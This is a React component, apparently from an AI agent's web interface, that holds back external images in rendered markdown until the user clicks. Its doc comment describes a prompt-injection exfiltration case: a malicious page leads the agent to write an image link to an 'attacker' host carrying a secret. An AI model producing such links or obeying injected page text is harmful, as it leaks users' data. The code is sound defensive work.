import React from "react";
import { ImageIcon } from "lucide-react";
import { ExtraProps } from "react-markdown";
import { useTranslation } from "react-i18next";
import { I18nKey } from "#/i18n/declaration";

/**
 * The host an image would be fetched from, or null when showing it tells
 * nobody outside the app anything (own origin, relative path, blob:). Parsed
 * the way the browser does, so `//host` and `/\host` count as another site.
 */
function externalImageHost(src: string): string | null {
  try {
    const url = new URL(src, document.baseURI);
    if (url.origin === window.location.origin) return null;
    return url.host || url.protocol;
  } catch {
    return src;
  }
}

/**
 * An image in rendered markdown. The text often comes from an agent, and an
 * agent that read a malicious page can be made to write
 * `![](https://attacker/?d=<secret>)`: the browser would send the secret just
 * by drawing the reply. An image from another site therefore waits for a
 * click, and its address is not in the page before that.
 */
function MarkdownImage({
  src,
  alt,
  title,
  width,
  height,
}: React.ImgHTMLAttributes<HTMLImageElement>) {
  const { t } = useTranslation("openhands");
  // The approved address, not a flag: while a reply streams in, the same
  // element can be given a different one.
  const [approvedSrc, setApprovedSrc] = React.useState<string | null>(null);
  const address = typeof src === "string" ? src : "";
  const host = address ? externalImageHost(address) : null;

  if (host !== null && approvedSrc !== address) {
    return (
      <button
        type="button"
        data-testid="markdown-external-image"
        // Badges are images inside links; this click must not follow the link.
        onClick={(event) => {
          event.preventDefault();
          event.stopPropagation();
          setApprovedSrc(address);
        }}
        className="inline-flex max-w-full items-center gap-1.5 rounded-md border border-[var(--oh-border)] bg-[var(--oh-surface-raised)] px-2 py-1 text-left align-middle text-xs text-[var(--oh-foreground)] hover:bg-[var(--oh-interactive-hover)]"
      >
        <ImageIcon className="size-3.5 shrink-0" aria-hidden />
        <span className="min-w-0 [overflow-wrap:anywhere]">
          {t(I18nKey.COMMON$SHOW_IMAGE_FROM, { host })}
          {alt ? ` (${alt})` : null}
        </span>
      </button>
    );
  }

  return (
    <img
      // Before `src`, so the request already goes out without a referrer.
      referrerPolicy={host !== null ? "no-referrer" : undefined}
      loading={host !== null ? "lazy" : undefined}
      src={address || undefined}
      alt={alt ?? ""}
      title={title}
      width={width}
      height={height}
    />
  );
}

export function img({
  src,
  alt,
  title,
  width,
  height,
}: React.ClassAttributes<HTMLImageElement> &
  React.ImgHTMLAttributes<HTMLImageElement> &
  ExtraProps) {
  return (
    <MarkdownImage
      src={src}
      alt={alt}
      title={title}
      width={width}
      height={height}
    />
  );
}
